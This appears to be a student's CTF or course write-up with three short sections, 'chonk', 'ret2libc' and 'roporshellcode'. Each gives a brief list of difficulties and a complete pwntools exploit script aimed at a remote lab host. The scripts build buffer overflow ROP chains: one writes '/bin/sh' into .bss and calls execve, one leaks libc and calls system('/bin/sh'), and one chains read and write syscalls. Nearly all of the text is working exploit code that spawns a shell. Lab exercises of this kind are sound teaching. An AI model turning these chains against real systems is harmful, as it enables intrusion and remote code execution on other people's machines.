# chonk

## General overview of problems faced

- Figuring out how to write `/bin/sh/\x00` into some address and able to get that address to pass onto RDI
- understanding how to look for ROP gadgets and choosing the best ones that isn't complex but short and does the work.

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "7001"
local = "./chonk"

p = remote(host, port)
# p = process(local)

pop_rdi = 0x4788b3
pop_rsi = 0x477e3d
mov_rdi_rcx = 0x469216
pop_rax = 0x4213eb
pop_rbx = 0x471b37
mov_rdx_rbx_syscall = 0x41f78b
ret = 0x44d384

pop_rcx = 0x4125c2

binsh = b"/bin/sh\x00"
bss_addr = 0x4abac0

exploit = b'a' * 16
exploit += p64(pop_rdi)
exploit += p64(bss_addr)
exploit += p64(pop_rcx)
exploit += b"/bin/sh\x00"
exploit += p64(mov_rdi_rcx)

exploit += p64(pop_rdi)
exploit += p64(bss_addr)

exploit += p64(pop_rsi)
exploit += p64(0)
exploit += p64(pop_rax)
exploit += p64(0x3b)
exploit += p64(pop_rbx)
exploit += p64(0)
exploit += p64(mov_rdx_rbx_syscall)

p.sendline(exploit)
p.interactive()
```

# ret2libc

## General overview of problems faced

- Figuring out what is the remote libc via the leaked address of setbuf
- understanding how to look for ROP gadgets and choosing the best ones that isn't complex but short and does the work.
- slowly finding all the necessary symbols and rop gadgets in the libc file

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "7002"
local = "./ret2libc"

p = remote(host, port)
# p = process(local)

libc_file = "/lib/x86_64-linux-gnu/libc.so.6"
remote_libc = "libc6_2.39-0ubuntu8.6_amd64.so"

libc = ELF(remote_libc)
rop = ROP(remote_libc)

p.recvuntil(b"- ")
setbuf_addr = int(p.recvline().strip().split(b' ')[0], 16)
libc.address = setbuf_addr - libc.symbols['setbuf']


payload = b'A' * 1240
pop_rdi = libc.address + rop.find_gadget(["pop rdi", "ret"]).address
payload += p64(pop_rdi)
payload += p64(next(libc.search(b"/bin/sh")))
payload += p64(libc.address + rop.find_gadget(["ret"]).address)
payload += p64(libc.symbols["system"])

p.sendline(payload)

p.interactive()
```

# roporshellcode

## General overview of problems faced

- Figuring out how to write read and write syscalls in ROP
- Figuring out where my rsi for read, which the pointer of the buffer is at.
- understanding how to look for ROP gadgets and choosing the best ones that isn't complex but short and does the work.

## Script/Command used

```python
from pwn import *

host = "6447.lol"
port = "7003"
local = "./roporshellcode"

p = remote(host, port)
# p = process(local)
# context.log_level = 'debug'
context.arch = "amd64"
p.recvuntil(b"fd: ")

fd = int(p.recvline().strip(), 16)
print(fd)
p.recvuntil(b"data: \n")

xor_rdx = 0x4011bf # rdx = 0
push_rbp = 0x4011ba
mov_rax_rdx_mov_rdi_rdx = 0x4011d4 # set rax = rdi = 0
inc_rdi = 0x4011db # rdi == fd
add_rdx = 0x4011cf # 100 * rdx
mov_rbp_rsp = 0x4011bb # rbp = rsp
mov_rsi_rsp_rsp_rbp = 0x401210 # rsi = rsp
syscall = 0x4011c3

exploit = b'A' * 16

# read()
exploit += p64(mov_rbp_rsp)
exploit += p64(mov_rsi_rsp_rsp_rbp)
exploit += p64(xor_rdx)
exploit += p64(mov_rax_rdx_mov_rdi_rdx)

for i in range(fd):
	exploit += p64(inc_rdi)

for i in range(100):
	exploit += p64(add_rdx)

exploit += p64(syscall)

# write()
exploit += p64(xor_rdx)
exploit += p64(add_rdx)
exploit += p64(mov_rax_rdx_mov_rdi_rdx)

for i in range(99):
	exploit += p64(add_rdx)

# exploit += p64(mov_rbp_rsp)
# exploit += p64(mov_rsi_rsp_rsp_rbp)
exploit += p64(syscall)

# pause()
p.sendline(exploit)
p.interactive()
```
